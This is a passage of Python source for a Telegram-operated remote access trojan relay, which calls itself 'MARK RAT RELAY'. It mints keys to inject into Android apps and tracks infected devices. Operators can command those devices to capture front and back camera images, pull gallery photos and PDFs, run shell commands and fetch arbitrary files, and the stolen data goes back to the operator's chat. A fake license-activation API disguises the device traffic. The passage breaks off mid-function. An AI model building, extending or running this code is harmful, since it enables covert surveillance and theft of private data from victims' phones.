                    dev.key = info.get("key", "")
                    dev.label = info.get("label", "")
                return dev
    return None


def device_lines(chat_id=None, owner_view: bool = True):
    kids = known_kids()
    lines = []
    now = time.time()
    for kid in kids:
        if not owner_view and key_owner_chat(kid) != int(chat_id):
            continue
        dev = get_device(kid)
        with STATE.lock:
            info = STATE.keys.get(kid)
            if isinstance(info, dict):
                if not dev.key:
                    dev.key = info.get("key", "")
                if not dev.label:
                    dev.label = info.get("label", "")
            bound = STATE.bindings.get(kid, "")
        age = now - dev.last_seen if dev.last_seen else None
        status = "online" if (age is not None and age < ONLINE_WINDOW_SECONDS) else "offline"
        if age is not None:
            status += f" {int(age)}s ago"
        label = dev.label or "-"
        key = dev.key or "(key unknown)"
        model = f" device={dev.device}" if dev.device else ""
        binding = f" hwid={bound[:12]}" if bound else ""
        owner_tag = ""
        if owner_view:
            owner_id = key_owner_chat(kid)
            owner_tag = f" owner={admin_display(owner_id)}({owner_id})" if owner_id is not None else ""
        lines.append(f"{kid}  {key}  {label}  {status}{model}{binding}{owner_tag}")
    return lines


REPLY_MENU_MAP = {
    "New Key": "/newkey device",
    "Devices": "/ls",
    "Status": "/status",
    "My ID": "/myid",
    "Guide": "/info",
    "Admins": "/admins",
    "Help": "/help",
    # legacy emoji labels from the first keyboard version
    "🔑 New Key": "/newkey device",
    "📱 Devices": "/ls",
    "📊 Status": "/status",
    "🆔 My ID": "/myid",
    "📖 Guide": "/info",
    "👑 Admins": "/admins",
    "❓ Help": "/help",
}


def reply_menu_keyboard(owner_view: bool):
    rows = [
        [premium_kbutton("New Key", "🔑", "success"), premium_kbutton("Devices", "📱", "primary")],
        [premium_kbutton("Status", "📊", "primary"), premium_kbutton("My ID", "🆔", "primary")],
        [premium_kbutton("Guide", "📖", "primary"), premium_kbutton("Help", "❓", "primary")],
    ]
    if owner_view:
        rows.append([premium_kbutton("Admins", "👑", "primary")])
    return {
        "keyboard": rows,
        "resize_keyboard": True,
        "is_persistent": True,
        "input_field_placeholder": "Pick an action or type a command…",
    }


def inline_menu_keyboard(owner_view: bool):
    rows = [
        [premium_button("New Key", "m:newkey", "🔑", "success"), premium_button("Devices", "m:ls", "📱", "primary")],
        [premium_button("Status", "m:status", "📊", "primary"), premium_button("My ID", "m:myid", "🆔", "primary")],
        [premium_button("Guide", "m:info", "📖", "primary"), premium_button("Help", "m:help", "❓", "primary")],
    ]
    if owner_view:
        rows.append([premium_button("Admins", "m:admins", "👑", "primary")])
    return {"inline_keyboard": rows}


def device_actions_keyboard(kid: str):
    return {"inline_keyboard": [
        [
            premium_button("Ping", f"d:{kid}:ping", "⚡️", "success"),
            premium_button("Info", f"d:{kid}:info", "ℹ️", "primary"),
            premium_button("Grant", f"d:{kid}:grant", "🔐", "primary"),
        ],
        [
            premium_button("Cam Front", f"d:{kid}:cam front", "📷", "primary"),
            premium_button("Cam Back", f"d:{kid}:cam back", "📷", "primary"),
        ],
        [
            premium_button("Gallery 6", f"d:{kid}:gallery 6", "🖼", "primary"),
            premium_button("PDF 5", f"d:{kid}:pdf 5", "📄", "primary"),
        ],
        [
            premium_button("Shell help", f"d:{kid}:shellhelp", "💻", "primary"),
            premium_button("Get help", f"d:{kid}:gethelp", "📂", "primary"),
        ],
        [
            premium_button("Devices", "m:ls", "📱", "primary"),
            premium_button("Menu", "m:menu", "🏠", "primary"),
        ],
    ]}


def devices_inline_keyboard(chat_id, owner_view: bool):
    now = time.time()
    rows = []
    for kid in known_kids():
        if not owner_view and key_owner_chat(kid) != int(chat_id):
            continue
        dev = get_device(kid)
        online = bool(dev.last_seen and now - dev.last_seen < ONLINE_WINDOW_SECONDS)
        label = dev.label or "device"
        state = "online" if online else "offline"
        rows.append([premium_button(
            f"{label} · {kid} · {state}",
            f"d:{kid}:menu",
            "📱",
            "success" if online else "primary",
        )])
    rows.append([
        premium_button("Refresh", "m:ls", "🔄", "primary"),
        premium_button("Menu", "m:menu", "🏠", "primary"),
    ])
    return {"inline_keyboard": rows}


def newkey_inline_keyboard():
    return {"inline_keyboard": [
        [premium_button("Devices", "m:ls", "📱", "primary"), premium_button("Status", "m:status", "📊", "primary")],
        [premium_button("Guide", "m:info", "📖", "primary"), premium_button("Menu", "m:menu", "🏠", "primary")],
    ]}


def menu_text(owner_view: bool) -> str:
    lines = [
        "🏠 MARK RAT RELAY — MAIN MENU",
        "━━━━━━━━━━━━━━━━━━━━━━━",
        "🔑 New Key — mint a RAT key + full inject code",
        "📱 Devices — device list, tap one for controls",
        "📊 Status — uptime, relay URL, online count",
        "🆔 My ID — your chat id and role",
        "📖 Guide — setup, client API, device commands",
        "❓ Help — command cheat sheet",
    ]
    if owner_view:
        lines.append("👑 Admins — owner-only admin list")
    lines.append("")
    lines.append("👇 Tap a button below, or use the keyboard at the bottom.")
    return "\n".join(lines)


def send_main_menu(chat_id: int, owner_view: bool, edit_message_id=None) -> None:
    text = menu_text(owner_view)
    markup = inline_menu_keyboard(owner_view)
    if edit_message_id:
        result = tg_edit_message(chat_id, edit_message_id, text, reply_markup=markup)
        if result.get("ok"):
            return
    tg_send_message(chat_id, text, reply_markup=markup)


def handle_callback_query(callback_id: str, chat_id: int, data: str, message_id=None) -> None:
    chat_id = int(chat_id)
    if not is_admin_chat(chat_id):
        tg_answer_callback(callback_id, "🚫 not authorized — ask owner: /addadmin <your id>", show_alert=True)
        return
    owner_view = is_owner_chat(chat_id)
    data = data or ""

    if data.startswith("m:"):
        action = data[2:]
        if action == "newkey":
            tg_answer_callback(callback_id, "🔑 minting a fresh key…")
            handle_chat_message(chat_id, "/newkey device")
            return
        if action == "menu":
            tg_answer_callback(callback_id, "🏠 main menu")
            send_main_menu(chat_id, owner_view, edit_message_id=message_id)
            return
        mapping = {
            "ls": "/ls",
            "status": "/status",
            "info": "/info",
            "help": "/help",
            "myid": "/myid",
            "admins": "/admins",
        }
        command = mapping.get(action)
        if command:
            tg_answer_callback(callback_id, "⏳ loading…")
            handle_chat_message(chat_id, command)
            return
        tg_answer_callback(callback_id, "unknown menu action")
        return

    if data.startswith("d:"):
        parts = data.split(":", 2)
        if len(parts) != 3:
            tg_answer_callback(callback_id, "bad button data", show_alert=True)
            return
        kid_arg, action = parts[1], parts[2]
        dev = resolve_device_arg(kid_arg)
        if dev is None:
            tg_answer_callback(callback_id, "device not found — /ls", show_alert=True)
            return
        if not can_manage_key(chat_id, dev.kid):
            tg_answer_callback(callback_id, "🚫 that device belongs to another admin", show_alert=True)
            return
        label = dev.label or dev.kid
        if action == "menu":
            tg_answer_callback(callback_id, f"⚙️ {label} controls")
            text = (
                f"⚙️ DEVICE CONTROLS — {label}\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"🆔 id: {dev.kid}\n"
                f"🔑 key: {dev.key or '(unknown)'}\n"
                f"📱 model: {dev.device or '(not reported yet)'}\n"
                f"👇 Tap an action below. For /shell and /get, send text with id prefix."
            )
            if message_id:
                result = tg_edit_message(chat_id, message_id, text, reply_markup=device_actions_keyboard(dev.kid))
                if result.get("ok"):
                    return
            tg_send_message(chat_id, text, reply_markup=device_actions_keyboard(dev.kid))
            return
        if action in ("shellhelp", "gethelp"):
            hint = f"{dev.kid}: /shell <command>" if action == "shellhelp" else f"{dev.kid}: /get <absolute path>"
            tg_answer_callback(callback_id, f"✍️ send: {hint}", show_alert=True)
            return
        command = "/" + action.strip()
        enqueue_command(dev, command)
        tg_answer_callback(callback_id, f"📡 sent {command} → {label}")
        tg_send_message(chat_id, f"📡 -> {label} {command}", reply_markup=device_actions_keyboard(dev.kid))
        return

    tg_answer_callback(callback_id, "unknown button")


def handle_device_command(chat_id: int, text: str, owner_view: bool) -> None:
    match = re.match(r"^([A-Za-z0-9]{4,8})\s*[:> ]\s*(/.*)$", text, re.S)
    if match:
        target = resolve_device_arg(match.group(1))
        command = match.group(2).strip()
        if target is None:
            tg_send_message(chat_id, f"no device matches prefix {match.group(1)!r}. /ls")
            return
        if not owner_view and key_owner_chat(target.kid) != int(chat_id):
            tg_send_message(chat_id, "that device belongs to another admin. /ls")
            return
        if command:
            enqueue_command(target, command)
            tg_send_message(chat_id, f"-> {(target.label or target.kid)} {command}")
        return

    targets = []
    for kid in known_kids():
        if not owner_view and key_owner_chat(kid) != int(chat_id):
            continue
        targets.append(get_device(kid))
    if not targets:
        tg_send_message(chat_id, "no devices yet. /newkey <label>, integrate the key, then run the app once.")
        return
    for dev in targets:
        enqueue_command(dev, text)
    labels = ", ".join((dev.label or dev.kid) for dev in targets)
    tg_send_message(chat_id, f"-> {len(targets)} device(s): {labels}")


def handle_chat_message(chat_id: int, text: str, chat_type: str = "private") -> None:
    if chat_type and chat_type != "private":
        return
    chat_id = int(chat_id)
    text = (text or "").strip()
    if not text:
        return
    text = REPLY_MENU_MAP.get(text, text)

    if STATE.owner_chat_id is None:
        if text == "/start" or text.startswith("/start "):
            if BIND_CODE:
                tg_send_message(chat_id, "send /bind <code> to claim this bot")
                return
            with STATE.lock:
                if STATE.owner_chat_id is None:
                    STATE.owner_chat_id = chat_id
                    STATE.save()
            print(f"[owner] bound chat id {chat_id} via /start")
            send_long(chat_id, "👑 owner bound.\n\n" + guide_text(chat_id), reply_markup=reply_menu_keyboard(True))
            send_main_menu(chat_id, True)
            return
        if text.startswith("/bind"):
            parts = text.split(None, 1)
            if BIND_CODE and len(parts) == 2 and hmac.compare_digest(parts[1].strip(), BIND_CODE):
                with STATE.lock:
                    if STATE.owner_chat_id is None:
                        STATE.owner_chat_id = chat_id
                        STATE.save()
                print(f"[owner] bound chat id {chat_id} via /bind")
                send_long(chat_id, "👑 owner bound.\n\n" + guide_text(chat_id), reply_markup=reply_menu_keyboard(True))
                send_main_menu(chat_id, True)
            else:
                tg_send_message(chat_id, "bad or missing bind code")
            return
        # No owner yet: guide them to send /start.
        tg_send_message(chat_id, f"chat id: {chat_id}\nbot not bound yet. send /start to claim owner.")
        return

    if not is_admin_chat(chat_id):
        tg_send_message(chat_id, f"chat id: {chat_id}\nnot authorized. ask owner: /addadmin {chat_id} <name>")
        return

    owner_view = is_owner_chat(chat_id)
    token = text.split(None, 1)[0]
    command = token.split("@", 1)[0].lower()
    rest = text[len(token):].strip()

    if command in ("/help", "/menu"):
        send_long(chat_id, HELP_TEXT, reply_markup=reply_menu_keyboard(owner_view))
        send_main_menu(chat_id, owner_view)
    elif command == "/start":
        send_long(chat_id, guide_text(chat_id), reply_markup=reply_menu_keyboard(owner_view))
        send_main_menu(chat_id, owner_view)
    elif command in ("/info", "/guide"):
        send_long(chat_id, guide_text(chat_id))
    elif command in ("/myid", "/whoami"):
        tg_send_message(chat_id, f"🆔 chat id: {chat_id}\n🪪 role: {'👑 owner' if owner_view else '🛡 admin'} ({admin_display(chat_id)})")
    elif command == "/status":
        with STATE.lock:
            total_keys = len(STATE.keys)
            admins = len(STATE.admins)
            revoked = len(STATE.revoked)
        devices = [get_device(kid) for kid in known_kids()]
        online = sum(1 for dev in devices if dev.last_seen and time.time() - dev.last_seen < ONLINE_WINDOW_SECONDS)
        lines = [
            "📊 RELAY STATUS",
            "━━━━━━━━━━━━━━━━━━━━━━━",
            f"🌐 relay: {PUBLIC_URL or '(PUBLIC_URL not set)'}",
            f"🧩 app: {APP_NAME} / {APP_ID}",
            f"⏱ uptime: {int(time.time() - STARTED_AT)}s",
            f"🔑 keys: {total_keys} | 👥 admins: {admins} | ⛔️ revoked: {revoked}",
            f"📱 devices: {len(devices)} known, 🟢 {online} online (45s window)",
            f"⏳ session TTL: {SESSION_TTL_SECONDS // 60} min | 📡 poller: running",
        ]
        send_long(chat_id, "\n".join(lines), reply_markup=inline_menu_keyboard(owner_view))
    elif command == "/newkey":
        label = sanitize_label(rest or "device")
        key = make_key()
        normalized = normalize_key(key)
        raw = b32decode(normalized)
        kid = raw[:4].hex()
        with STATE.lock:
            STATE.keys[kid] = {
                "key": key,
                "label": label,
                "created": time.time(),
                "owner": chat_id,
            }
            STATE.revoked.pop(kid, None)
            STATE.save()
        dev = get_device(kid)
        with dev.cond:
            dev.key = key
            dev.label = label
        body = "🔑 NEW KEY MINTED\n━━━━━━━━━━━━━━━━━━━━━━━\n" + "\n".join(integration_lines(kid, key, label))
        body += f"\n\n📬 Every message/file from this key arrives in your chat ({chat_id})."
        send_long(chat_id, body, reply_markup=newkey_inline_keyboard())
    elif command == "/code":
        if not rest:
            tg_send_message(chat_id, "usage: /code <key|id|label>")
            return
        kid = resolve_key_kid(rest)
        if not kid:
            tg_send_message(chat_id, "no matching key/id/label. /ls")
            return
        if not can_manage_key(chat_id, kid):
            tg_send_message(chat_id, "that key belongs to another admin.")
            return
        with STATE.lock:
            info = STATE.keys.get(kid)
        if not isinstance(info, dict):
            tg_send_message(chat_id, f"{kid} has no stored key. Mint one with /newkey <label>.")
            return
        send_long(chat_id, "\n".join(integration_lines(kid, info.get("key", ""), info.get("label", "device"))))
    elif command in ("/ls", "/keys", "/devices"):
        lines = device_lines(chat_id, owner_view)
        if lines:
            body = "📱 DEVICES & KEYS\n━━━━━━━━━━━━━━━━━━━━━━━\n" + "\n".join(lines)
        else:
            body = "📭 no keys yet — tap 🔑 New Key or use /newkey <label>"
        send_long(chat_id, body, reply_markup=devices_inline_keyboard(chat_id, owner_view))
    elif command == "/unbind":
        if not rest:
            tg_send_message(chat_id, "usage: /unbind <key|id|label>")
            return
        kid = resolve_key_kid(rest)
        if not kid:
            tg_send_message(chat_id, "no matching key/id/label")
            return
        if not can_manage_key(chat_id, kid):
            tg_send_message(chat_id, "that key belongs to another admin.")
            return
        with STATE.lock:
            old = STATE.bindings.pop(kid, None)
            STATE.save()
        drop_sessions_for(kid)
        tg_send_message(chat_id, f"unbound {kid}" if old else f"{kid} was not bound")
    elif command == "/revoke":
        if not rest:
            tg_send_message(chat_id, "usage: /revoke <key|id|label>")
            return
        kid = resolve_key_kid(rest)
        if not kid:
            tg_send_message(chat_id, "no matching key/id/label")
            return
        if not can_manage_key(chat_id, kid):
            tg_send_message(chat_id, "that key belongs to another admin.")
            return
        with STATE.lock:
            STATE.revoked[kid] = time.time()
            STATE.bindings.pop(kid, None)
            STATE.save()
        drop_sessions_for(kid)
        with _devices_lock:
            _devices.pop(kid, None)
        tg_send_message(chat_id, f"revoked {kid}")
    elif command == "/addadmin":
        if not owner_view:
            tg_send_message(chat_id, "owner only.")
            return
        parts = rest.split(None, 1)
        if not parts:
            tg_send_message(chat_id, "usage: /addadmin <chat_id> [name]")
            return
        try:
            target_id = int(parts[0])
        except ValueError:
            tg_send_message(chat_id, "chat_id must be numeric. Ask them to send /start to @ratrp_bot to see it.")
            return
        if target_id == chat_id:
            tg_send_message(chat_id, "you are already the owner.")
            return
        name = sanitize_label(parts[1] if len(parts) > 1 else "", "admin")
        with STATE.lock:
            existing = STATE.admins.get(str(target_id))
            STATE.admins[str(target_id)] = {
                "label": name,
                "added": time.time(),
                "added_by": chat_id,
            }
            STATE.save()
        print(f"[admin] added {target_id} ({name})")
        tg_send_message(chat_id, f"admin {'updated' if existing else 'added'}: {target_id} ({name})")
        welcome = (
            f"🎉 you are now admin '{name}' on @ratrp_bot.\n"
            f"🆔 chat id: {target_id}\n\n"
            "🚀 Start here:\n"
            "🔑 /newkey <label> - mint your own RAT-... key + full code\n"
            "📱 /ls - your keys/devices\n"
            "📖 /info - complete guide (client code, inject, API, device commands)\n"
            "🏠 /menu - tap-button control panel\n"
            "❓ /help - command list\n\n"
            "📬 Anything an APK/client using your key sends arrives in this chat."
        )
        tg_send_message(target_id, welcome, reply_markup=reply_menu_keyboard(False))
    elif command == "/deladmin":
        if not owner_view:
            tg_send_message(chat_id, "owner only.")
            return
        if not rest:
            tg_send_message(chat_id, "usage: /deladmin <chat_id>")
            return
        try:
            target_id = int(rest.split()[0])
        except ValueError:
            tg_send_message(chat_id, "chat_id must be numeric. /admins")
            return
        with STATE.lock:
            removed = STATE.admins.pop(str(target_id), None)
            moved = 0
            if removed:
                for info in STATE.keys.values():
                    if isinstance(info, dict) and str(info.get("owner")) == str(target_id):
                        info["owner"] = chat_id
                        moved += 1
                STATE.save()
        if not removed:
            tg_send_message(chat_id, f"{target_id} is not an admin. /admins")
            return
        print(f"[admin] removed {target_id}")
        tg_send_message(chat_id, f"removed admin {target_id}; {moved} key(s) moved to you")
        tg_send_message(target_id, "your admin access was removed by the owner.")
    elif command == "/admins":
        if not owner_view:
            tg_send_message(chat_id, "owner only.")
            return
        with STATE.lock:
            owner_id = STATE.owner_chat_id
            admins = dict(STATE.admins)
            keys = dict(STATE.keys)
        counts = {}
        for info in keys.values():
            if not isinstance(info, dict):
                continue
            try:
                oid = int(info.get("owner") if info.get("owner") is not None else owner_id)
            except (TypeError, ValueError):
                oid = owner_id
            counts[oid] = counts.get(oid, 0) + 1
        lines = [f"owner: {owner_id} (keys: {counts.get(owner_id, 0)})"]
        if not admins:
            lines.append("no admins yet. /addadmin <chat_id> <name>")
        for key in sorted(admins, key=lambda v: v):
            info = admins[key]
            lines.append(f"admin: {key} ({info.get('label', 'admin')}) keys: {counts.get(int(key), 0)}")
        tg_send_message(chat_id, "\n".join(lines))
    elif command == "/assign":
        if not owner_view:
            tg_send_message(chat_id, "owner only.")
            return
        parts = rest.rsplit(None, 1) if rest else []
        if len(parts) != 2:
            tg_send_message(chat_id, "usage: /assign <key|id|label> <chat_id>")
            return
        kid = resolve_key_kid(parts[0])
        if not kid:
            tg_send_message(chat_id, "no matching key/id/label")
            return
        try:
            target_id = int(parts[1])
        except ValueError:
            tg_send_message(chat_id, "target chat_id must be numeric. /admins")
            return
        if not (target_id == STATE.owner_chat_id or str(target_id) in STATE.admins):
            tg_send_message(chat_id, "target must be the owner or an admin. /admins")
            return
        with STATE.lock:
            info = STATE.keys.get(kid)
            if not isinstance(info, dict):
                tg_send_message(chat_id, f"{kid} has no stored key. /newkey first.")
                return
            info["owner"] = target_id
            STATE.save()
        tg_send_message(chat_id, f"{kid} ({info.get('label', 'device')}) now reports to {admin_display(target_id)} ({target_id})")
        if target_id != chat_id:
            tg_send_message(target_id, f"key {kid} ({info.get('label', 'device')}) was assigned to you; its data arrives here.")
    elif text.startswith("/") or re.match(r"^[A-Za-z0-9]{4,8}\s*[:>]\s*/", text):
        handle_device_command(chat_id, text, owner_view)
    else:
        send_long(chat_id, HELP_TEXT)


def handle_owner_message(chat_id: int, text: str) -> None:
    # Backwards-compatible wrapper used by older tests/tools.
    handle_chat_message(chat_id, text, "private")


def telegram_loop() -> None:
    backoff = 1.0
    while True:
        try:
            response = tg_api("getUpdates", {
                "offset": STATE.tg_offset,
                "timeout": 25,
                "allowed_updates": ["message", "callback_query"],
            }, timeout=40.0)
            if not response.get("ok"):
                raise RuntimeError(response.get("description", "getUpdates failed"))
            backoff = 1.0
            changed = False
            for update in response.get("result", []):
                try:
                    update_id = int(update.get("update_id", 0))
                except (TypeError, ValueError):
                    continue
                if update_id >= STATE.tg_offset:
                    STATE.tg_offset = update_id + 1
                    changed = True
                callback = update.get("callback_query")
                if callback:
                    try:
                        cb_id = callback.get("id")
                        cb_data = callback.get("data") or ""
                        cb_message = callback.get("message") or {}
                        cb_chat = cb_message.get("chat") or {}
                        cb_chat_id = cb_chat.get("id")
                        cb_chat_type = cb_chat.get("type") or "private"
                        cb_message_id = cb_message.get("message_id")
                        if cb_id and cb_chat_id is not None and cb_chat_type == "private":
                            handle_callback_query(cb_id, int(cb_chat_id), cb_data, cb_message_id)
                    except Exception as error:  # keep the poller alive
                        print(f"[owner] callback error: {error}")
                    continue
                message = update.get("message") or {}
                chat = message.get("chat") or {}
                sender = message.get("from") or {}
                chat_id = chat.get("id")
                chat_type = chat.get("type") or "private"
                text = (message.get("text") or "").strip()
                if chat_id is None or not text or sender.get("is_bot"):
                    continue
                if chat_type != "private":
                    continue
                try:
                    handle_chat_message(int(chat_id), text, chat_type)
                except Exception as error:  # keep the poller alive
                    print(f"[owner] handler error: {error}")
            if changed:
                STATE.save()
        except Exception as error:
            print(f"[telegram] poll error: {error}")
            time.sleep(backoff)
            backoff = min(30.0, backoff * 2.0)


# --------------------------------------------------------------------------
# HTTP API for the APK
# --------------------------------------------------------------------------

def parse_multipart(content_type: str, body: bytes):
    match = re.search(r'boundary=(?:"([^"]+)"|([^;]+))', content_type or "")
    if not match:
        return None, None
    boundary = (match.group(1) or match.group(2)).strip().encode("utf-8")
    delimiter = b"--" + boundary
    fields = {}
    files = []
    for part in body.split(delimiter)[1:]:
        if part.startswith(b"--"):
            break
        if part.startswith(b"\r\n"):
            part = part[2:]
        header_blob, separator, data = part.partition(b"\r\n\r\n")
        if not separator:
            continue
        if data.endswith(b"\r\n"):
            data = data[:-2]
        headers = {}
        for line in header_blob.split(b"\r\n"):
            key, sep, value = line.partition(b":")
            if sep:
                headers[key.decode("utf-8", "replace").strip().lower()] = value.decode("utf-8", "replace").strip()
        disposition = headers.get("content-disposition", "")
        name_match = re.search(r'name="([^"]*)"', disposition)
        if not name_match:
            continue
        name = name_match.group(1)
        file_match = re.search(r'filename="([^"]*)"', disposition)
        if file_match:
            files.append({
                "field": name,
                "filename": file_match.group(1),
                "mime": headers.get("content-type", "application/octet-stream"),
                "data": data,
            })
        else:
            fields[name] = data.decode("utf-8", "replace")
    return fields, files


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    server_version = "RatRelay/1.0"

    def log_message(self, fmt, *args):
        sys.stdout.write("[http] " + (fmt % args) + "\n")
        sys.stdout.flush()

    def send_json(self, code: int, payload: dict, head_only: bool = False) -> None:
        body = json.dumps(payload, ensure_ascii=False).encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.send_header("Connection", "close")
        self.end_headers()
        if head_only:
            return
        try:
            self.wfile.write(body)
        except (BrokenPipeError, ConnectionResetError):
            pass

    def do_HEAD(self):
        try:
            path = urllib.parse.urlsplit(self.path).path.rstrip("/") or "/"
            if path == "/healthz":
                self.send_json(200, {"ok": True}, head_only=True)
            else:
                self.send_json(404, {"ok": False, "error_code": 404, "description": "not found"}, head_only=True)
        except (BrokenPipeError, ConnectionResetError):
            pass

    def read_body(self, limit: int):
        raw_length = self.headers.get("Content-Length")
        if raw_length is None:
            return b""
        try:
            length = int(raw_length)
        except ValueError:
            return None
        if length < 0 or length > limit:
            return None
        remaining = length
        chunks = []
        while remaining > 0:
            chunk = self.rfile.read(min(remaining, 1024 * 1024))
            if not chunk:
                return None
            chunks.append(chunk)
            remaining -= len(chunk)
        return b"".join(chunks)

    def send_envelope_ok(self, data: dict, message: str = "OK") -> None:
        self.send_json(200, {
            "success": True,
            "message": message,
            "errorCode": None,
            "requestId": str(uuid.uuid4()),
            "ok": True,
            "data": data,
        })

    def send_envelope_error(self, http_code: int, error_code: str, message: str) -> None:
        self.send_json(http_code, {
            "success": False,
            "message": message,
            "errorCode": error_code,
            "requestId": str(uuid.uuid4()),
            "ok": False,
            "error_code": http_code,
            "description": message,
        })

    def read_json_object(self, limit: int = MAX_JSON_BODY):
        body = self.read_body(limit)
        if body is None:
            return None
        if not body:
            return {}
        try:
            payload = json.loads(body.decode("utf-8"))
        except (ValueError, UnicodeDecodeError):
            return None
        return payload if isinstance(payload, dict) else None

    def require_client_session(self, payload=None):
        token = token_from_request(self.headers, payload)
        session = lookup_session(token)
        if not session:
            self.send_envelope_error(401, "SESSION_EXPIRED", "session missing, expired, or revoked; activate license again")
            return None, None
        return token, session

    # ---- Steroid-style client auth API -----------------------------------

    def handle_client_init(self):
        payload = self.read_json_object()
        if payload is None:
            self.send_envelope_error(400, "INVALID_JSON", "request body must be a JSON object")
            return
        name = str(payload.get("name") or "").strip()
        owner_id = str(payload.get("ownerId") or payload.get("owner_id") or "").strip()
        secret = str(payload.get("secret") or "").strip()
        version = str(payload.get("version") or "").strip() or APP_VERSION
        if not name or not owner_id or not secret:
            self.send_envelope_error(400, "MISSING_CREDENTIALS", "name, ownerId and secret are required")
            return
        if not app_credentials_match(name, owner_id, secret):
            self.send_envelope_error(401, "INVALID_APPLICATION", "application credentials are invalid")
            return
        self.send_envelope_ok({
            "initialized": True,
            "applicationId": APP_ID,
            "name": APP_NAME,
            "version": APP_VERSION,
            "minSupportedVersion": APP_VERSION,
            "sessionDurationMinutes": SESSION_TTL_SECONDS // 60,
            "allowInstallationBinding": True,
            "publicVariables": {"relay": "telegram"},
        }, "Application initialized.")

    def handle_client_activate(self):
        payload = self.read_json_object()
        if payload is None:
            self.send_envelope_error(400, "INVALID_JSON", "request body must be a JSON object")
            return
        key = str(
            payload.get("licenseKey")
            or payload.get("license_key")
            or payload.get("key")
            or ""
        ).strip()
        if not key:
            self.send_envelope_error(400, "MISSING_LICENSE", "licenseKey is required")
            return
        verified = verify_key(key)
        if not verified:
            self.send_envelope_error(401, "INVALID_LICENSE", "license key is invalid or revoked")
            return
        kid, canonical = verified
        installation_id = clean_installation_id(str(
            payload.get("installationId")
            or payload.get("installation_id")
            or payload.get("hwid")
            or self.headers.get("X-Installation-Id")
            or ""
        ).strip())
        label = str(payload.get("label") or "").strip()
        if not label:
            label = urllib.parse.unquote(self.headers.get("X-Rat-Label") or "").strip()
        label = re.sub(r"[\r\n]", " ", label)[:48]
        device_name = str(payload.get("deviceName") or payload.get("device_name") or "").strip()
        if not device_name:
            device_name = urllib.parse.unquote(self.headers.get("X-Rat-Device") or "").strip()
        device_name = re.sub(r"[\r\n]", " ", device_name)[:64]

        with STATE.lock:
            info = STATE.keys.get(kid)
            if not isinstance(info, dict):
                info = {
                    "key": canonical,
                    "label": label or "android",
                    "created": time.time(),
                    "owner": STATE.owner_chat_id,
                }
                STATE.keys[kid] = info
                STATE.revoked.pop(kid, None)
                STATE.save()
            elif not info.get("label") and label:
                info["label"] = label
                STATE.save()
            if info.get("owner") is None and STATE.owner_chat_id is not None:
                info["owner"] = STATE.owner_chat_id
                STATE.save()
            bound = STATE.bindings.get(kid, "")
            if bound and installation_id and bound != installation_id:
                self.send_envelope_error(403, "INSTALLATION_MISMATCH", "license is bound to another installation; owner must /unbind it")
                return
            if installation_id and not bound:
                STATE.bindings[kid] = installation_id
                STATE.save()
            elif bound:
                installation_id = bound
            label = info.get("label", "") or label or "android"
            bound_now = STATE.bindings.get(kid, "")

        touch_device(kid, canonical, label, device_name or "auth-client")
        token, expires = create_session(kid, canonical, bound_now or installation_id)
        self.send_envelope_ok({
            "sessionToken": token,
            "sessionTokenType": "Bearer",
            "expiresIn": SESSION_TTL_SECONDS,
            "expiresAt": expires,
            "applicationId": APP_ID,
            "installationId": bound_now or installation_id,
            "license": {"id": kid, "label": label},
        }, "License activated.")

    def handle_client_session_check(self):
        payload = self.read_json_object()
        if payload is None:
            payload = {}
        token, session = self.require_client_session(payload)
        if not session:
            return
        expires = refresh_session(token, session)
        dev = get_device(session["kid"])
        with dev.cond:
            dev.last_seen = time.time()
        self.send_envelope_ok({
            "valid": True,
            "sessionToken": token,
            "expiresAt": expires,
            "expiresIn": SESSION_TTL_SECONDS,
            "license": {"id": session["kid"]},
        }, "Session valid.")

    def handle_client_data(self):
        body = self.read_body(MAX_JSON_BODY)
        if body is None:
            self.send_envelope_error(413, "BODY_TOO_LARGE", "request body exceeds limit")
            return
        content_type = (self.headers.get("Content-Type") or "").lower()
        payload = {}
        raw_text = ""
        if "application/json" in content_type:
            try:
                parsed = json.loads(body.decode("utf-8")) if body else {}
            except (ValueError, UnicodeDecodeError):
                parsed = None
            if isinstance(parsed, dict):
                payload = parsed
            elif parsed is not None:
                raw_text = json.dumps(parsed, ensure_ascii=False) if not isinstance(parsed, str) else parsed
        else:
            raw_text = body.decode("utf-8", "replace")
            if "application/x-www-form-urlencoded" in content_type:
                form = urllib.parse.parse_qs(raw_text, keep_blank_values=True)
                if "text" in form:
                    payload = {"text": form["text"][0]}
                    raw_text = ""
        token, session = self.require_client_session(payload)
        if not session:
            return
        text = ""
        for field in ("text", "data", "message", "payload"):
            value = payload.get(field)
            if value is None:
                continue
            if isinstance(value, (dict, list)):
                text = json.dumps(value, ensure_ascii=False)
            else:
                text = str(value)
            break
        if not text:
            text = raw_text
        if not text:
            self.send_envelope_error(400, "EMPTY_DATA", "text or data is required")
            return
        owner = key_owner_chat(session["kid"])
        if owner is None:
            self.send_envelope_error(503, "OWNER_NOT_BOUND", "owner chat not bound; send /start to the bot")
            return
        dev = get_device(session["kid"])
        with STATE.lock:
            info = STATE.keys.get(session["kid"])
            if isinstance(info, dict) and not dev.label:
                dev.label = str(info.get("label", ""))
        prefix = f"[{dev.label}] " if dev.label else ""
        result = tg_send_message(owner, prefix + text)
        if not result.get("ok"):
            self.send_envelope_error(502, "TELEGRAM_ERROR", str(result.get("description", "telegram error"))[:300])
            return
        refresh_session(token, session)
        self.send_envelope_ok({"delivered": True, "chars": len(text), "licenseId": session["kid"]}, "Data delivered.")

    def handle_client_file(self):
        body = self.read_body(MAX_UPLOAD + 1_000_000)
        if body is None:
            self.send_envelope_error(413, "FILE_TOO_LARGE", "upload exceeds limit")
            return
        fields, files = parse_multipart(self.headers.get("Content-Type", ""), body)
        if fields is None or not files:
            self.send_envelope_error(400, "FILE_REQUIRED", "multipart file is required")
            return
        token, session = self.require_client_session(fields)
        if not session:
            return
        file_part = files[0]
        data = file_part["data"]
        if not data:
            self.send_envelope_error(400, "EMPTY_FILE", "file is empty")
            return
        owner = key_owner_chat(session["kid"])
        if owner is None:
            self.send_envelope_error(503, "OWNER_NOT_BOUND", "owner chat not bound; send /start to the bot")
            return
        filename = file_part["filename"] or "file.bin"
        mime = file_part["mime"] or mimetypes.guess_type(filename)[0] or "application/octet-stream"
        want_photo = str(fields.get("photo", "0")).lower() in ("1", "true", "yes")
